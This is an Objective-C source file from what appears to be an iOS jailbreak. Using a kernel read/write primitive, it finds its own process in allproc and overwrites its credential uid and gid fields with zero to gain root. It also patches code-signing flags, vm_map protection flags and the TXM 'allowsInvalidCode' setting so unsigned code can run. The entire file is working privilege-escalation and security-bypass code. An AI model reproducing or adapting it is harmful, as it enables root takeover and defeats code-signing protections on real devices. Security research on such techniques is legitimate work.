#import "jb_session.h"
#import "jb_offsets.h"

#import "../krw/krw.h"

#import <unistd.h>

static NSString *gJBError = @"";

static void JBLog(jb_log_block_t logger, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static void JBLog(jb_log_block_t logger, NSString *format, ...)
{
    if (!logger) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    logger(line);
}

static int JBFail(NSString *message)
{
    gJBError = [message copy] ?: @"unknown jailbreak error";
    return (int)KRWStatusVerificationFailed;
}

static BOOL JBIsKernelPointer(uint64_t value)
{
    return value != 0 &&
        (value & 0xffff800000000000ULL) == 0xffff800000000000ULL;
}

/* 39-bit kernel VA canonicalization: strip data-PAC bits without
 * authenticating them, then restore the canonical high bits. Matches the
 * kernel that Terminus profiles run (A12+, 39-bit kernel VA). */
static uint64_t JBCanonicalize39(uint64_t value)
{
    const uint64_t mask = 0x7fffffffffULL;
    value &= mask;
    if (value & 0x4000000000ULL) value |= ~mask;
    return value;
}

static int JBRead64(uint64_t address, uint64_t *value, jb_log_block_t logger,
                    NSString *label)
{
    uint64_t raw = 0;
    int status = krw_kreadbuf(address, &raw, sizeof(raw));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ read at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ read 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    *value = JBCanonicalize39(raw);
    return KRWStatusOK;
}

static int JBRead32(uint64_t address, uint32_t *value, jb_log_block_t logger,
                    NSString *label)
{
    uint32_t raw = 0;
    int status = krw_kreadbuf(address, &raw, sizeof(raw));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ read at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ read 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    *value = raw;
    return KRWStatusOK;
}

static int JBWrite32(uint64_t address, uint32_t value, jb_log_block_t logger,
                     NSString *label)
{
    int status = krw_kwritebuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ write at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ write 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    return KRWStatusOK;
}

static int JBWrite8(uint64_t address, uint8_t value, jb_log_block_t logger,
                    NSString *label)
{
    int status = krw_kwritebuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ write at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ write 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    return KRWStatusOK;
}

/* Follows allproc and returns the caller's own proc. Read-only until the
 * caller decides to patch; every step validates a back-pointer so a wrong
 * allproc address aborts long before any write. */
static int JBFindSelfProc(uint64_t allproc, uint64_t *selfProc,
                          jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t first = 0;
    int status = JBRead64(allproc, &first, logger, @"allproc.lh_first");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(first)) {
        return JBFail(@"allproc head was not a kernel pointer");
    }

    /* kernproc (proc0) check: le_prev of the first element must point back
     * at the list head, and its PID must be 0. */
    uint64_t prev = 0;
    status = JBRead64(first + o->proc_list_prev, &prev, logger,
                      @"proc0.le_prev");
    if (status != KRWStatusOK) return status;
    if (prev != allproc) {
        return JBFail([NSString stringWithFormat:
            @"allproc back-pointer mismatch (expected 0x%016llx got 0x%016llx)",
            allproc, prev]);
    }
    uint32_t pid0 = UINT32_MAX;
    status = JBRead32(first + o->proc_pid, &pid0, logger, @"proc0.p_pid");
    if (status != KRWStatusOK) return status;
    if (pid0 != 0) {
        return JBFail([NSString stringWithFormat:
            @"allproc first element pid %u is not proc0", pid0]);
    }

    uint32_t want = (uint32_t)getpid();
    uint64_t cur = first;
    for (unsigned i = 0; i < 4096; i++) {
        uint32_t pid = UINT32_MAX;
        status = JBRead32(cur + o->proc_pid, &pid, logger, @"proc.p_pid");
        if (status != KRWStatusOK) return status;
        if (pid == want) {
            *selfProc = cur;
            JBLog(logger, @"JB SELF pid=%u proc=0x%016llx scan=%u", want,
                cur, i);
            return KRWStatusOK;
        }
        uint64_t next = 0;
        status = JBRead64(cur + o->proc_list_next, &next, logger,
                          @"proc.le_next");
        if (status != KRWStatusOK) return status;
        if (!JBIsKernelPointer(next)) break;
        if (next == cur) break;
        cur = next;
    }
    return JBFail([NSString stringWithFormat:
        @"pid %u was not reachable from allproc", want]);
}

/* Validates the proc -> proc_ro -> task -> proc_ro loop and the task map
 * pointer before anything is patched. */
static int JBResolveObjects(uint64_t selfProc, uint64_t *selfProcRO,
                            uint64_t *selfTask, uint64_t *selfMap,
                            uint64_t *selfPmap, jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t raw = 0;

    int status = JBRead64(selfProc + o->proc_proc_ro, &raw, logger,
                          @"proc.p_proc_ro");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"proc_ro was not a kernel pointer");
    uint64_t procRO = raw;

    status = JBRead64(procRO + o->proc_ro_task, &raw, logger,
                      @"proc_ro.pr_task");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"task from proc_ro was invalid");
    uint64_t task = raw;

    /* task = proc + sizeof(proc) since iOS 16; the loop pointer must agree. */
    if (task != selfProc + o->proc_struct_size) {
        return JBFail([NSString stringWithFormat:
            @"task 0x%016llx is not proc+0x%x", task, o->proc_struct_size]);
    }

    status = JBRead64(task + o->task_bsd_info_ro, &raw, logger,
                      @"task.bsd_info_ro");
    if (status != KRWStatusOK) return status;
    if (raw != procRO) {
        return JBFail([NSString stringWithFormat:
            @"task bsd_info_ro 0x%016llx did not point back to proc_ro 0x%016llx",
            raw, procRO]);
    }

    status = JBRead64(task + o->task_map, &raw, logger, @"task.map");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"task map was invalid");
    uint64_t map = raw;

    status = JBRead64(map + o->vm_map_pmap, &raw, logger, @"vm_map.pmap");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"pmap was invalid");

    *selfProcRO = procRO;
    *selfTask = task;
    *selfMap = map;
    *selfPmap = raw;
    JBLog(logger, @"JB OBJECTS ro=0x%016llx task=0x%016llx map=0x%016llx pmap=0x%016llx",
        procRO, task, map, raw);
    return KRWStatusOK;
}

/* Copies uid/gid fields from the kernel process's credential. MAC label
 * slot 0 is the jailbreak-server marker (see Dopamine jbdomain_root.c);
 * with no launchd hook installed, 0 is the neutral value and the remaining
 * label slots are left untouched. */
static int JBRootCredential(uint64_t kernProc, uint64_t procRO,
                            jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t raw = 0;

    int status = JBRead64(procRO + o->proc_ro_ucred, &raw, logger,
                          @"proc_ro.ucred");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"self ucred was invalid");
    uint64_t cred = raw;

    status = JBRead64(kernProc + o->proc_proc_ro, &raw, logger,
                      @"kernproc.p_proc_ro");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"kernproc ro was invalid");
    uint64_t kernRO = raw;

    status = JBRead64(kernRO + o->proc_ro_ucred, &raw, logger,
                      @"kernproc.ro.ucred");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"kernel ucred was invalid");
    uint64_t kernCred = raw;

    status = JBRead64(kernCred + o->ucred_label, &raw, logger,
                      @"kerncred.label");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"kernel label was invalid");
    uint64_t kernLabel = raw;

    status = JBRead64(cred + o->ucred_label, &raw, logger, @"cred.label");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"self label was invalid");
    uint64_t label = raw;

    /* cr_uid/cr_ruid/cr_svuid are one aligned qword. */
    status = JBWrite32(cred + o->ucred_uid, 0, logger, @"ucred.uid");
    if (status != KRWStatusOK) return status;
    status = JBWrite32(cred + o->ucred_ruid, 0, logger, @"ucred.ruid");
    if (status != KRWStatusOK) return status;
    status = JBWrite32(cred + o->ucred_svuid, 0, logger, @"ucred.svuid");
    if (status != KRWStatusOK) return status;
    /* cr_ngroups and cr_groups[0] are one aligned qword: 16 groups, gid 0. */
    status = JBWrite32(cred + o->ucred_ngroups, 16, logger, @"ucred.ngroups");
    if (status != KRWStatusOK) return status;
    status = JBWrite32(cred + o->ucred_groups, 0, logger, @"ucred.groups[0]");
    if (status != KRWStatusOK) return status;
    for (unsigned g = 1; g < 16; g++) {
        status = JBWrite32(cred + o->ucred_groups + 4u * g, 0, logger,
            [NSString stringWithFormat:@"ucred.groups[%u]", g]);
        if (status != KRWStatusOK) return status;
    }
    status = JBWrite32(cred + o->ucred_rgid, 0, logger, @"ucred.rgid");
    if (status != KRWStatusOK) return status;
    status = JBWrite32(cred + o->ucred_svgid, 0, logger, @"ucred.svgid");
    if (status != KRWStatusOK) return status;
    /* MAC label slot 0 selects the bootstrap entitlement profile. */
    status = JBWrite32(label + 0x8, 0, logger, @"label.slot0");
    if (status != KRWStatusOK) return status;

    JBLog(logger, @"JB CRED cred=0x%016llx kerncred=0x%016llx label=0x%016llx",
        cred, kernCred, label);
    return KRWStatusOK;
}

static int JBPatchCodeSign(uint64_t selfProcRO, uint64_t selfTask,
                           uint64_t selfMap, uint64_t selfPmap,
                           jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t raw = 0;

    uint32_t csflags = 0;
    int status = JBRead32(selfProcRO + o->proc_ro_csflags, &csflags, logger,
                          @"proc_ro.csflags");
    if (status != KRWStatusOK) return status;
    uint32_t patched = (csflags & ~(JB_CS_KILL | JB_CS_HARD)) | JB_CS_DEBUGGED;
    if (patched != csflags) {
        status = JBWrite32(selfProcRO + o->proc_ro_csflags, patched, logger,
                           @"proc_ro.csflags");
        if (status != KRWStatusOK) return status;
    }
    JBLog(logger, @"JB CSFLAGS 0x%08x -> 0x%08x", csflags, patched);

    /* task_can_transfer_memory_ownership lets the process adopt JIT and
     * memory ownership semantics the root profile expects. */
    status = JBWrite8(selfTask + o->task_transfer_own, 1, logger,
                      @"task.transfer_ownership");
    if (status != KRWStatusOK) return status;

    /* vm_map flags: stop switch_protect, allow debugged invalid pages. */
    uint32_t mapFlags = 0;
    status = JBRead32(selfMap + o->vm_map_flags, &mapFlags, logger,
                      @"vm_map.flags");
    if (status != KRWStatusOK) return status;
    uint32_t patchedMapFlags = mapFlags;
    patchedMapFlags &= ~(1u << JB_VMFLAG_SWITCH_PROTECT);
    patchedMapFlags |= (1u << JB_VMFLAG_CS_DEBUGGED);
    if (patchedMapFlags != mapFlags) {
        status = JBWrite32(selfMap + o->vm_map_flags, patchedMapFlags, logger,
                           @"vm_map.flags");
        if (status != KRWStatusOK) return status;
    }
    JBLog(logger, @"JB MAPFLAGS 0x%08x -> 0x%08x", mapFlags, patchedMapFlags);

    /* pmap_cs: mark this pmap's TXM address space as allowing invalid code. */
    status = JBRead64(selfPmap + o->pmap_txm_space, &raw, logger,
                      @"pmap.txm_address_space");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"pmap TXM space was invalid");
    status = JBWrite8(raw + o->txm_allow_invalid, 1, logger,
                      @"TXM.allowsInvalidCode");
    if (status != KRWStatusOK) return status;
    JBLog(logger, @"JB TXM space=0x%016llx allowsInvalidCode=1", raw);

    return KRWStatusOK;
}

int jb_rootify_self(jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    if (!krw_is_ready()) {
        return JBFail(@"KRW is not initialized");
    }
    KRWInfo info = krw_info();
    if (!info.kernelSlide) {
        return JBFail(@"kernel slide is not resolved");
    }
    uint64_t allproc = o->allproc_static + info.kernelSlide;
    uint64_t kernProc = o->kernproc_static + info.kernelSlide;
    JBLog(logger, @"JB BEGIN slide=0x%016llx allproc=0x%016llx kernproc=0x%016llx",
        info.kernelSlide, allproc, kernProc);
    JBLog(logger, @"JB PRE getuid=%d getpid=%d", (int)getuid(),
        (int)getpid());

    uint64_t selfProc = 0, procRO = 0, task = 0, map = 0, pmap = 0;
    int status = JBFindSelfProc(allproc, &selfProc, logger);
    if (status != KRWStatusOK) return status;

    /* kernproc must resolve before it can be used as the credential anchor. */
    uint64_t kernRO = 0;
    status = JBRead64(kernProc + o->proc_proc_ro, &kernRO, logger,
                      @"kernproc.p_proc_ro");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(kernRO)) return JBFail(@"kernproc ro was invalid");

    status = JBResolveObjects(selfProc, &procRO, &task, &map, &pmap, logger);
    if (status != KRWStatusOK) return status;

    status = JBRootCredential(kernProc, procRO, logger);
    if (status != KRWStatusOK) return status;

    status = JBPatchCodeSign(procRO, task, map, pmap, logger);
    if (status != KRWStatusOK) return status;

    uid_t uid = getuid();
    JBLog(logger, @"JB POST getuid=%d", (int)uid);
    if (uid != 0) {
        return JBFail([NSString stringWithFormat:
            @"getuid() still %d after credential patch", (int)uid]);
    }
    return KRWStatusOK;
}

NSString *jb_last_error(void)
{
    return gJBError;
}
